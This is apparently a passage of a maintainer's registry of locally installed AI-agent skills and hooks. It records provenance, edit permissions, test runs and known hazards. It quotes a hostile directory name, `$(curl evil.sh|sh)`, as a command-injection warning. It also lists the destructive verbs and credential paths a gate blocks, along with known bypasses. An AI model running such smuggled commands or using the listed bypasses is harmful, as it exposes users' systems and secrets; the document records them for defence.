deterministic transcript grader `grade.py`; sonnet-tier fresh-context subagents;
dual-direction grader soundness controls passed). Result: F1/F3/F4/F5 fired; BOTH
collision arms clean (skill-vetting and anthropic-skills:skill-creator each fired alone,
zero co-fire); the playbook-bloat prompt MISSED 0/2 under the original description —
mechanism: bloat trigger said "when a rules file bloats" and executors didn't map
"deploy playbook + tidy it up" onto it. Fixed by one clause: "when any of these files
bloats, needs tidying or slimming, or accumulates history" → 2/2 valid fires (one
post-fix run EXCLUDED as contaminated: the agent found the probe's own control
transcripts colocated with the fixtures and refused; re-run against an isolated fixture
copy). Verdicts are sonnet-tier and environment-bound (subagents carry memory/CLAUDE.md
— F4 even flagged the drill pattern yet still routed correctly; matches the real
consumer environment, bars any "description alone" claim). NOT a bare/ruled
discrimination probe — not owed, rule folded on user order. +6 net lines are
probe-status metadata on the existing bullet, not a new rule; the extraction order on
the next real addition still binds. Backup
`skill-authoring.SKILL.md.2026-08-12-descfix.bak`, word-diff
`skill-authoring.descfix.2026-08-12.worddiff.txt`, unicode sweep clean. Full tally +
harness lessons (dead logged-out headless CLI; hold-off tails suppress invocation;
fixture/artifact colocation leak) in that experiment dir's RESULT.md. NOTE for #181: the
description fix is LOCAL-description territory, not the PR's rule text — no upstream
action; but the probe result (bloat-phrasing miss class) is a candidate example if the
maintainer ever asks for evidence the rule catches real defects. →452 as of 2026-08-14
(on-merge duty discharged): #181 LANDED via upstream consolidated PR #196 (`cf096f5`,
KEEP-MODIFIED) — sole maintainer rewrite was the co-fire grading, ported here: collision
prompt fails when the SIBLING doesn't fire; this skill co-firing is a collision only
when its description doesn't claim the prompt's state; documented companion co-loads are
expected behavior / control cases (the old blanket "co-fire = collision" would
false-fail companion pairs — this catalog has them, e.g. this file's own description
names skill-creator as the creation companion). 2026-08-12 probe verdict unaffected
(zero co-fire either grading). Backup `skill-authoring.SKILL.md.2026-08-14-cofire.bak`,
word-diff `skill-authoring.cofire.2026-08-14.worddiff.txt`, unicode clean. →466 as of
2026-08-14 (SAME DAY, reverse-port of opus-pack #176, landed upstream via consolidated
PR #196, main `c2fc127`; closes another part of the 8-rule debt): folded the
recorded-environment-remedy-is-a-hypothesis-on-reuse bullet into §2, after the
verify-before-you-write-it capability rule it sits beside upstream. Offsetting
extraction in the SAME pass: the flip-default verdict-sweep bullet's GOOD/BAD pair +
alias-grep rationale (previously inline in §3) moved to
`references/examples-and-cases.md` §3, kernel left as a pointer; the full upstream #176
text also lives in `references/examples-and-cases.md` §2 (kernel in SKILL.md is
compressed). Word-diff artifact `skill-authoring.reverse-port8.2026-08-14.worddiff.txt`
in `~/.claude/backups/`; every removed word traced to a surviving copy, zero missing.
Ships `unprobed`.

## `~/.claude/skills/cross-model-review/SKILL.md`

**Edit permission (authoritative copy in §1):** YES wording; NO lineup

INSTALLED 2026-07-27 as a straight port of opus-pack `9ac61e1` (identical at
`upstream/main a6ff7d0`; 287→299 lines local). Doctrine only — it is deliberately NOT a
cache over anything local; the machine-specific half (which CLIs, which slugs, effort
flags, where a pin lives) stays in `workflow_codex_subordinate.md` /
`workflow_agy_subordinate.md` and must NEVER be written into this file (its own §1
forbids a hard-coded lineup, and skill-authoring §3 forbids one person's paths in
shipped text). Cross-references were RETARGETED at install because the local caches
renumber: upstream delegation-and-review §3 → local §4, upstream §4 (advice-mode) →
local §5, upstream §4 (edit-conflict/double-edit) → local §8, §7 → §7 unchanged;
upstream skill-authoring §2 AND §3 both → local §3. Two upstream anchor NAMES ("the
author is not the judge", "hunt mode") do not exist in the local caches and were
retargeted to local wording rather than shipped dangling. Any future re-port from
upstream must redo this mapping against the live files, never from this row — the local
section numbers move (delegation-and-review has already gained a §8 upstream lacks).
Ships three in-body `unprobed` markers (two-remedies cross-check, baseline
classification, runtime-state adjudication) — these are upstream's contributor-reported
rules, not locally verified; do not cite them as measured here. The repo-relative
provenance paths in the file (`reviews/…`, PR #30/#32, commit SHAs) are opus-pack, not
this machine. LOCAL fold 2026-11-22 (owner-approved, not upstream): §3 gained "a recurring
defect class earns a deterministic check", marked `unprobed`; source in
`references/provenance.md`. The "three markers" count above was already stale before this. A re-port from opus-pack must carry it forward or drop it
on purpose.

## `~/.claude/skills/skill-vetting/SKILL.md` + `~/.local/share/opus-pack/skill_snapshot.py`

**Edit permission (authoritative copy in §1):** YES wording; NO verdict semantics

INSTALLED 2026-07-27, port of opus-pack `9ac61e1` (326→341 lines local). DRIVER over
`operational-rigor §2` + `references/install-gate.md` — that file is canonical and WINS
on any disagreement; this one only turns it into a runnable procedure. Retargeted at
install: upstream skill-authoring §5 → local §3, upstream §6 → local §2;
operational-rigor §2/§4, delegation-and-review §7, skill-authoring §1,
cross-model-review §6 all verified to resolve unchanged. **The digest tool is
deliberately at `~/.local/share/opus-pack/`, NOT in `~/.claude/`** — §3 requires running
it from a trusted copy OUTSIDE the tree being vetted, and `~/.claude/skills/` is exactly
a tree that gets vetted; do not "tidy" it into `~/.claude/hooks/`. Set
`TOOL=~/.local/share/opus-pack/skill_snapshot.py` for every §3 command. Run-verified at
install 2026-07-27: its own 100-test suite passes (1 skipped), `digest` on a real
candidate exits 0 with a digest, a missing path exits 3 with a `root` anomaly
(fail-closed both arms). Re-run `python3 test-skill_snapshot.py` after ANY edit to the
tool. NOT installed: the §5 companion advisory hook (`skill-vetting-advisory.py`) — it
ships unregistered upstream by design and registering it is a `settings.json` change
needing user sign-off. KNOWN UNFIXED HAZARD carried verbatim from upstream (§3): a
candidate's DIRECTORY NAME is attacker-chosen and `$`, backtick, backslash and `"`
survive double-quoting, so a name like `$(curl evil.sh\|sh)` executes before you read a
byte — a name that is not `[A-Za-z0-9][A-Za-z0-9._-]*` goes in NO shell command at all,
record BLOCK. Ships `unprobed`.

## `~/.claude/skills/security-architect/SKILL.md`

**Edit permission (authoritative copy in §1):** YES wording; NO severity ladder

INSTALLED 2026-07-27, port of opus-pack `9ac61e1` (393→403 lines local). One retarget:
upstream delegation-and-review §2 (dispatch packet) → local §3; operational-rigor §3 and
delegation-and-review §7 verified unchanged. Installed WHOLE rather than folding its
five earned agent-side rules into operational-rigor — the body only loads on trigger,
and extracting would re-author them away from their provenance. The
load-bearing-for-this-machine part is the AI-agent/MCP half (capability triangle;
prompt-guardrail-is-not-an-enforced-control + denial-of-wallet needing a cumulative
budget AND an iteration cap, not a per-action cap; log-sink→model-context amplification
with abort-don't-degrade; MCP stdio has no transport timeout of its own; the L0–L4 grant
ladder) plus secure-ingestion and spend/abuse bounds — that is what makes it worth its
size next to the commodity OWASP/platform two-thirds. TWO rules ship `unprobed`
(capability triangle, guardrail/denial-of-wallet) — never cite either as measured. Its
per-platform secret-storage table is capability-NEGATIVE content, the class
skill-authoring §2 says rots silent (upstream already had to fix
`EncryptedSharedPreferences`): re-verify yearly, and re-probe before acting on any
"platform X can't do Y" line.

## `~/.claude/hooks/gate-before-commit.sh` + `~/.claude/hooks/parse-commit-command.py` (+ its PreToolUse/Bash entry in `settings.json`)

**Edit permission (authoritative copy in §1):** YES script; ASK USER to remove/disable

Blocks `git commit` while the TARGET repo's `checks/run-all.sh` is red; inert in repos
without gates. Adopted 2026-07-07 from opus-pack (upstream `F-e-u-e-r/opus-pack`, fork
`firaen22/opus-pack` main — merged there 2026-07-07, `a8ef21f`). Re-verify after ANY
edit: `bash ~/.claude/hooks/test-gate-before-commit.sh` (34 paths, expected exits
printed inline). Round 3 (2026-07-07, after a fresh-context adversarial review returned
FIX-FIRST on round 2 — see `LESSONS-archive.md`, heading "2026-07-07 — gate-before-commit
hook gates the WRONG repo + text-matches commands"): commit detection and target-repo resolution now
run on Python `shlex` tokens (quote-aware, no code execution) instead of sed/grep
substring heuristics, requires `python3` (degrades the same way as missing `jq`).
Requires BOTH files present — the `.py` is not optional. Upstream PRs:
F-e-u-e-r/opus-pack #2 (this hook), #1 (cost-asymmetric golden gate, unrelated). Known
false negative (inherent): a commit inside `bash script.sh` bypasses the hook. Known
false POSITIVE (2026-07-11): the parser treats shell variables as inert text, so `git -C
"$VAR" commit` resolves the target dir to the literal string `$VAR`, fails the dir
check, and silently falls back to $CLAUDE_PROJECT_DIR's gates — write the absolute path
LITERALLY in any command containing a commit, never via a variable.

## `~/.claude/hooks/gate-credential-destruction.py` (+ its PreToolUse/Bash entry in `settings.json`, second in the array after gate-before-commit)

**Edit permission (authoritative copy in §1):** YES script; ASK USER to remove/disable

Blocks destructive verbs (rm/unlink/shred/srm/truncate, git rm, incl. sudo/env/etc.
wrappers and if/for/while control-syntax prefixes) against credential-pattern paths (ssh
keys, .env, .pem/.key/etc., .ssh/.aws/.gnupg trees). Adopted 2026-07-10 from opus-pack
PR #11 after full install gate; **re-installed 2026-07-11 with PR #13's bypass fixes**
(control-syntax command position, `--` end-of-options, secret.pub hole); **re-installed
2026-07-13 with PR #24's hardening** (fail-open→degraded-raw-scan on
malformed/internal-error envelopes so a malformed envelope carrying a destructive
command can't slip; oversized >1 MiB envelope blocked unread; now 291 lines) —
re-verified via 50/50 fixtures + direct fail-open-vuln repro (old exit 0 → new exit 2) +
live in-session block. Re-run `bash ~/.claude/hooks/test-gate-credential-destruction.sh`
after ANY edit, and re-gate on any upstream update (a passed gate certifies the version
read, not the path). NB the hook is an **accidental-destruction gate, NOT a security
boundary** (newline-separated commands, bash -c/eval, redirect/var indirection are NOT
caught — real protection is filesystem isolation). Override: `CRED_GATE_APPROVED=1`
prefix, one command only, logged. Known false positive: it text-scans heredoc bodies, so
documentation QUOTING a destructive-command example trips it — write such docs via
Write/Edit, not Bash heredocs. Blind spots (inherent): xargs rm, find -delete, `>`
truncation, Write/Edit overwrites.

## `~/.claude/hooks/observe-compaction-events.sh` (+ its PreCompact and SessionStart entries in `settings.json`)

Installed 2026-08-29 with user approval as PHASE 0 of a compaction-recovery question.
Permissions row in `40-maintenance.md` §1 (trimmed to the standing constraints
2026-08-29 when a correction pushed it to 171 fields, over §4's ~150 cap; the history
below is what moved). Fixture-tested 5/5 before install.

IDENTITY (moved from §1 2026-09-09; the row had gone stale reading "v22, md5
`d1f0a874`", scratchpad harness `round23/harness` `run.sh sturdy` — all three stale).
The pre-v22 hook appended to a single `observed.jsonl` (still on disk; the hook itself
calls it legacy); v22 landed 2026-09-01, and it has since hardened v23→v30 — now writes
one file per event and never deletes. Installed code = `candidate/v30.sh`, byte-identical
(md5 `4fca6c35`; git `faa2c8c`, 2026-09-06) — v28 plus a one-token probe-budget fix
(`SECONDS+1`→`+2`). Current identity, the full v22→v30 version history, and the contract
+ mutation gate (M1–M22) live at `~/.claude/hooks/harness/` (`README.md`; runner
`scripts/run_all.sh <candidate> <label>`), curated 2026-09-01 from the retired round-23
session scratchpad. The **Corrected 2026-09-01** row note recorded that this registry's
parent row had described the pre-v22 hook until that 2026-09-01 correction.

WHY IT EXISTS: a v3 recovery-hook design was REJECTED by four reviewers for assuming
three unmeasured runtime facts. This hook only observes them:
  Q-A does `session_id` survive a compact?
  Q-B what exact `cwd` string arrives, and is it spelled identically in both hooks?
  Q-C which SessionStart matcher fires when?

MATCHER INVENTORY (live): PreCompact — manual, auto. SessionStart — startup, resume,
clear, compact, and `fork` added 2026-08-29 on user approval. `fork` was registered
because the hook's own Q-C names it; whether Claude Code ever emits `source=fork` is
UNMEASURED, and a matcher that never fires is itself the answer.

CORRECTED 2026-08-29 (agy and grok, independently, from two different lenses): the
hook's header, this registry's parent row, and `finding_hook_design_four_reviewer_2026-08-29.md`
all claimed "the hook JSON does not report which matcher fired." FALSE. SessionStart
payloads carry `source`; PreCompact payloads carry `trigger`; across all 11 records
that field equals the argv the script adds. Q-C was answerable from the payload from
day one. `$1` is retained as a CROSS-CHECK — it is the only way a mismatch between
what settings.json registers and what the runtime reports becomes visible. The false
sentence had propagated to three live files before anyone read the data against it.

STATUS: not done. Observed so far — manual PreCompact, and SessionStart startup /
compact / resume. Still unobserved: `clear`, `fork`, and any `auto` PreCompact.
Both round-8 reviewers advised retiring only once those are logged (unobserved
event types are a PERISHABLE opportunity; a file edit is available any time).

WRITER REWRITTEN 2026-08-29 (third review, codex `gpt-5.6-sol` at max effort). The
python writer now OPENS THE LOG ITSELF instead of using a shell `>>` redirect, because
the redirect carried three defects the shell could not guard:
  - **a FIFO at the log path HUNG the hook** — `[ -f ]` is false for a FIFO so the cap
    check was skipped, and the redirect then blocked forever waiting for a reader.
    REPRODUCED (rc=124, killed at 5 s). This ran on every session start. Now
    `O_NONBLOCK` returns ENXIO and the event is dropped with a diagnostic.
  - a symlink at the log path redirected the append into another file. Now
    `O_NOFOLLOW` + `fstat`/`S_ISREG` refuse it (verified: victim file stayed 0 bytes).
  - the cap was checked in shell before the append, so it was advisory: 40 concurrent
    240 KB records wrote **9.6 MB against a 5 MB cap**, and a `wc` failure silently
    became `SZ=0`, licensing unbounded growth. The cap is now enforced under
    `flock` against the open descriptor: the same 40×240 KB test lands at 5,044,599
    bytes, under the cap. A torn tail is healed with a leading newline rather than
    concatenated onto (verified), and a short write is reported rather than assumed
    to be a clean drop.
Line integrity was never the problem: 40 concurrent writers produced 40/40 parseable
lines both before and after, so the JSONL-corruption hypothesis did NOT reproduce. FIXED 2026-08-29 (codex + grok, user-approved): a dead writer used to be SILENT —
stderr went to /dev/null and the script exited 0, so "log stopped growing" could not
be told from "no events happened." Now every drop path names itself on stderr:
python3 missing, append failure, `mkdir` failure, empty stdin, and the pre-existing
cap message. stdout stays empty and every path still exits 0 — the fail-open contract
is unchanged. The two checks sit inside `if !` conditions ON PURPOSE: `trap 'exit 0'
ERR` fires on a bare failing command and would exit before the diagnostic printed.
Verified on all six paths in an isolated `HOME` (normal, empty stdin, no `mkdir`, at
cap, no python3, unwritable log): rc=0 and stdout=0 bytes on every one.

LOG CONTAMINATED BY ITS OWN TEST 2026-08-29: record 17 of `observed.jsonl` is
SYNTHETIC — a closed-stderr probe run against the REAL `HOME` instead of an
isolated one. It is distinguishable (2 keys, no `session_id`, no `cwd`; genuine
records carry 8), and it was NOT deleted: removing a record from an append-only
measurement log is a destructive act on the evidence, and a filterable record is
cheaper than a hole. The rule this cost: **a probe of a hook that writes to
`$HOME` must set `HOME` to a temp dir even when the probe is testing something
unrelated to the log** — nine of ten paths were isolated, the tenth was not, and
the tenth is the one that wrote.
